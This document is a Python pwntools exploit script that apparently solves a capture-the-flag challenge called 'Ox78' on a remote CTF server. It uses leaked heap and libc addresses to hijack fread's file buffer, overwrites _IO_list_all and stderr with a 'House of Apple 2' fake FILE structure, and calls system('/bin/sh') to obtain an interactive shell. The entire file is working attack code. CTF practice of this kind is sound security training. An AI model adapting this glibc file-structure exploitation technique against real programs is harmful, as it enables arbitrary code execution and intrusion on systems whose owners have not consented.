from pwn import *

# context.log_level = 'debug'

def solve():
    exe = ELF('./Ox78')
    libc = ELF('./libc.so.6')
    context.binary = exe 
    
    # r = process('./Ox78')
    r = remote('tjc.tf', 31378)

    r.recvuntil(b"File Structure: ")
    fp_leak = int(r.recvline().strip(), 16)
    log.success(f"Heap fp leaked: {hex(fp_leak)}")

    r.recvuntil(b"libc leak as well: ")
    puts_leak = int(r.recvline().strip(), 16)
    log.success(f"puts leaked: {hex(puts_leak)}")

    libc.address = puts_leak - libc.sym['puts']
    log.info(f"libc base: {hex(libc.address)}")

    stderr_addr = libc.sym['_IO_2_1_stderr_']
    list_all = libc.sym['_IO_list_all']
    system_addr = libc.sym['system']
    wfile_jumps = libc.sym['_IO_wfile_jumps']

    # Calculate the exact bounds to span BOTH _IO_list_all and stderr
    start_addr = min(list_all, stderr_addr)
    end_addr = max(list_all + 8, stderr_addr + 0xe8)

    # ---------------------------------------------------------
    # Payload 1: Hijack fread to sweep the .data section
    # ---------------------------------------------------------
    payload1 = flat({
        0x00: 0xfbad2488,          
        0x38: start_addr,          # Start at the lowest address
        0x40: end_addr,            # End at the highest boundary
        0x70: 0                    
    }, filler=b'\x00', length=0x78)

    log.info("Sending Payload 1 (Hijacking fread buffer...)")
    r.send(payload1)

    # ---------------------------------------------------------
    # Payload 2: The sweeping payload (Fix _IO_list_all AND weaponize stderr)
    # ---------------------------------------------------------
    apple2 = flat({
        0x00: b'  /bin/sh\x00',    # Clean flags bypass
        0x18: 0,                   
        0x20: 0,                   
        0x28: 1,                   
        0x68: system_addr,         # _chain and wide_vtable->doallocate 
        0x88: stderr_addr + 0x80,  # _lock
        0xa0: stderr_addr,         # _wide_data points back to stderr
        0xc0: 0,                   
        0xd8: wfile_jumps,         
        0xe0: stderr_addr          # wide_vtable pointer
    }, filler=b'\x00', length=0xe8)       

    # Create a blank bytearray large enough to cover the distance
    payload2 = bytearray(end_addr - start_addr)

    # 1. Inject House of Apple 2 exactly at the stderr offset
    stderr_offset = stderr_addr - start_addr
    payload2[stderr_offset : stderr_offset + 0xe8] = apple2
    
    # 2. Inject stderr_addr exactly over _IO_list_all
    list_all_offset = list_all - start_addr
    payload2[list_all_offset : list_all_offset + 8] = p64(stderr_addr)

    sleep(0.5) 
    log.info(f"Sending Payload 2 (Sweeping {len(payload2)} bytes...)")
    r.send(bytes(payload2))

    log.success("Exiting program... The shell is yours.")
    r.interactive()

if __name__ == "__main__":
    solve()